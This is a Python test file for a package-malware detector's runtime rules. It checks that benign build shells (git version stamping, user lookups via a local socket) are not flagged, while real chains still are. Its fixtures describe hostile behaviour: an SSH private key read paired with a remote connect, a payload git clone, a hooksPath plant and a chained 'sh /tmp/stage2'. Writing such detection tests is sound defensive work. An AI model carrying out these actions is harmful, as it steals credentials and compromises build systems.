"""Policy v29: a build shell stamping a version is not malicious.

The sandbox can watch a `setup.py` stamp its version: `bash -c "type git"` and
`bash -c "git rev-parse --short HEAD"`. Each shell looked up the current user -- it read
`/etc/passwd` and connected to a local AF_UNIX socket, which the runtime files as a
network connect with no destination. Two rules took that as evidence: a sensitive read
next to network activity, and a build shell. Neither was the package reading a secret,
reaching out, or delivering anything.
"""

from __future__ import annotations

import json
from typing import Any

from hyena_contracts import Ecosystem, Evidence, SignalEnvelope, SignalSeverity, VerdictLabel
from hyena_llm.semantic import apply_verified_adjudication_with_records

from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _raw_verdict
from tests.llm.test_publish_and_probe_bounds_v25 import _build_run

READ_RULE = "DAST_OBSERVED_SENSITIVE_READ_TO_NETWORK"
SHELL_RULE = "DAST_OBSERVED_BUILD_SHELL_OR_DOWNLOADER"


def _event(value: Any, signal_type: str, event: dict[str, Any]) -> SignalEnvelope:
    return SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.dast_signals.run_id,
        producer=value.dast_signals.producer,
        signal_type=signal_type,
        severity=SignalSeverity.HIGH,
        confidence=0.9,
        evidence=[Evidence(kind="runtime", location="install:gvisor", excerpt=json.dumps(event))],
        payload_schema="fixture/dast/v1",
        payload={"ecosystem": "pypi", "stage": "install", "detail": event},
    )


def _rules(value: Any, signal: Any) -> list[str]:
    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )
    return [record.rule_id for record in records]


def _run(read: dict[str, Any], connect: dict[str, Any]) -> tuple[Any, Any]:
    value, signal = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    value.dast_signals.signals.extend(
        [
            _event(value, "file.sensitive_read", read),
            _event(value, "dast.pypi.network.network.connect", connect),
        ]
    )
    return value, signal


PASSWD = {"comm": "bash", "path": "/etc/passwd", "flags": 524288}
UNIX_SOCKET = {
    "comm": "bash",
    "args": "0x3 socket:[3], 0x7e {Family: AF_UNIX, Addr: /var/run/nscd/socket}, 0x6e)",
    "dst_ip": None,
}
REMOTE = {
    "comm": "python",
    "args": "0x3 socket:[6], 0x7e {Family: AF_INET, Addr: 203.0.113.7, Port: 443}, 0x10)",
    "dst_ip": "203.0.113.7",
}
SSH_KEY = {"comm": "python", "path": "/root/.ssh/id_rsa", "flags": 0}


def test_a_shell_looking_up_its_user_is_not_a_sensitive_read_to_network() -> None:
    """A version-stamping setup.py, as the sandbox recorded it."""

    assert READ_RULE not in _rules(*_run(PASSWD, UNIX_SOCKET))


def test_a_local_socket_is_not_network_activity() -> None:
    assert READ_RULE not in _rules(*_run(SSH_KEY, UNIX_SOCKET))


def test_a_connect_with_no_destination_is_not_network_activity() -> None:
    assert READ_RULE not in _rules(*_run(SSH_KEY, {"comm": "bash", "dst_ip": None}))


def test_the_account_database_is_not_a_secret_even_with_a_real_connection() -> None:
    assert READ_RULE not in _rules(*_run(PASSWD, REMOTE))


def test_a_key_read_and_a_remote_connection_are_still_the_chain() -> None:
    assert _rules(*_run(SSH_KEY, REMOTE)) == [READ_RULE]


def test_checking_that_git_exists_and_reading_the_revision_is_not_a_build_shell() -> None:
    value, signal = _build_run(
        ["bash", "-c", "type", "git"], ["bash", "-c", "git rev-parse --short HEAD"]
    )

    assert SHELL_RULE not in _rules(value, signal)


def test_command_v_is_a_lookup() -> None:
    value, signal = _build_run(["/bin/sh", "-c", "command -v nvcc"])

    assert SHELL_RULE not in _rules(value, signal)


def test_a_git_command_that_fetches_is_still_a_build_shell() -> None:
    value, signal = _build_run(["bash", "-c", "git clone https://example.test/payload.git"])

    assert _rules(value, signal) == [SHELL_RULE]


def test_git_config_that_writes_is_still_a_build_shell() -> None:
    """`git config core.hooksPath` is how a build plants a hook, not a read."""

    value, signal = _build_run(["bash", "-c", "git config core.hooksPath .hooks"])

    assert _rules(value, signal) == [SHELL_RULE]


def test_a_lookup_chained_to_something_else_is_still_a_build_shell() -> None:
    value, signal = _build_run(["bash", "-c", "type git && sh /tmp/stage2"])

    assert _rules(value, signal) == [SHELL_RULE]
